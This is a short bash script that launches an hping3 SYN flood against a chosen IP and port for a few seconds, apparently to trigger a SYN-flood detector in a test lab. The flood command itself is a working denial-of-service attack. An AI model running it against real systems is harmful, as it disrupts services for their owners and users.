#!/bin/bash
# SYN flood — triggers syn_flood detector (high volume SYN, low ACK/SYN ratio)
TARGET="${1:-172.28.0.20}"
PORT="${2:-80}"
hping3 -S --flood -p "$PORT" "$TARGET" &
HPING_PID=$!
sleep "${3:-5}"
kill "$HPING_PID" 2>/dev/null
wait "$HPING_PID" 2>/dev/null
